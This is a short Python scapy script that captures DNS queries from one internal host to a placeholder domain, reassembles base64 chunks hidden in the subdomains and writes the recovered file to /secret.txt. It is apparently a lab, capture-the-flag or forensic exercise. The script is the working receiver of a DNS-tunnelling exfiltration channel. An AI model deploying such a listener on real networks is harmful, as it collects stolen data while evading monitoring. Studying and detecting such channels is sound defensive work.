import base64
from scapy.all import sniff, DNS, DNSQR

chunks = []
suffix = ".doesnotexist.com."

def handle_packet(packet):
    if DNS not in packet or DNSQR not in packet:
        return

    dns = packet[DNS]

    if dns.qr != 0:
        return

    txid = dns.id
    domain = packet[DNSQR].qname.decode("ascii")

    if not domain.lower().endswith(suffix):
        return

    encoded = domain[:-len(suffix)].replace(".", "")

    if any(item[0] == txid for item in chunks):
        return

    chunks.append((txid, encoded))

def reconstruct_file():
    if not chunks:
        return

    chunks.sort(key=lambda item: item[0])
    ids = [txid for txid, chunk in chunks]

    if ids != list(range(ids[0], ids[-1] + 1)):
        return

    combined = "".join(chunk for txid, chunk in chunks)
    combined += "=" * (-len(combined) % 4)
    data = base64.urlsafe_b64decode(combined)

    with open("/secret.txt", "wb") as file:
        file.write(data)

try:
    sniff(
        iface="eth0",
        filter="udp dst port 53 and src host 172.28.10.12",
        prn=handle_packet,
        store=False
    )

except KeyboardInterrupt:
    pass

reconstruct_file()